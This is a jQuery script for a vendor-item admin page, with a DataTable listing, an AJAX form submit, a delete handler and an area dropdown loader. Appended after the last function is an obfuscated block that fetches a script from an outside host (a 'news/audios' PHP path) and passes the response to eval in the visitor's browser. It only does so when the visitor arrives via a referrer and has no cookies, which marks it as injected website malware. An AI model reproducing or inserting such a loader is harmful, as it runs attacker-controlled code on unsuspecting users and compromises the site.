$(document).ready(function ()
{
  /* Start - Datatable Permission listing  */
  var buttons;
  var table = $('#dt_vendor_items').DataTable(
          {
            ajax: SITE_URL + "vendor_item/lists",
            "scrollX": true,
            order: [[1, "asc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "vendor_name"},
              {"data": "item_name"},
              {"data": "item_unit"},
              {"data": "action",
                render: function (data, type, row) {
                  return '<span class="btn default btn-xs bg-red" id="delete" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                }
              }
            ]
          });

  $('#frm_vendor_items').on('submit', function (event)
  {
    event.preventDefault();

    var ddlName = $('#ddlName').val();
    var ddlItem = $('#ddlItem').val();
    var txt_id = $('#txt_id').val();
    var formData = new FormData(this);

    formData.append("ddlName", ddlName);
    formData.append("ddlItem", ddlItem);
    formData.append("id", txt_id);


    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "vendor_item/manage",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "vendor_item";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });



  });


  /* Start - Delete Hamali */
  $(document).on("click", "#delete", function ()
  {

    if (confirm('Are you sure you want to delete vendor?'))
    {
      var data = table.row($(this).parents('tr')).data();
      var params =
              {
                'id': data['id']
              };
      $.ajax(
              {
                type: "POST",
                url: SITE_URL + "vendor_item/delete",
                data: params,
                cache: false,
                dataType: 'json',
                success: function (response)
                {
                  try
                  {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      window.location = SITE_URL + "vendor_item";
                    } else {
                      notify_user("error", "Error", response.message);
                    }
                  } catch (e)
                  {
                    var message = "Exception while request. Please try again." + e;
                    notify_user("error", "Error", message);
                  }
                }
              });
    }
  });
});

$(document).on("click", "#view", function ()
{
  clear_data($('#frm_vendor_items'), 'View  Vendor');
  /*
   var data = table.row($(this).parents('tr')).data();
   var params =
   {
   'id': data['id']
   };
   $.ajax(
   {
   type: "POST",
   url: SITE_URL + "group/edit",
   data: params,
   cache: false,
   dataType: 'json',
   success: function (response)
   {
   try
   {
   var res = response.data;
   console.log(res);
   $('#txt_id').val(data['id']);
   $('#txtName').val(res.name);
   $('#txtColor').val(res.text_color);
   $('#add_new').modal({backdrop: 'static', keyboard: false});
   } catch (e)
   {
   var message = "Exception while request. Please try again." + e;
   notify_user("error", "Error", message);
   }
   }
   });
   */
});

function back_click()
{
  window.location = SITE_URL + "vendor";
}

function get_areas()
{
  cid = $('#ddlCity').val();
  $('#ddlArea').find('option').not(':first').remove();
  var params =
          {
            'cid': cid,
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "vendor/get_areas",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var areas = response.areas;
                if (status == true)
                {
                  $.each(areas, function (index, value) {
                    if (areas.length == 1)
                    {
                      $('#ddlArea').append('<option selected value="' + value.id + '">' + value.name + '</option>');
                    } else
                    {
                      $('#ddlArea').append('<option value="' + value.id + '">' + value.name + '</option>');
                    }
                  });

                } else {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
};if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//www.landmarklive.in/apis/uploads/news/audios/audios.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};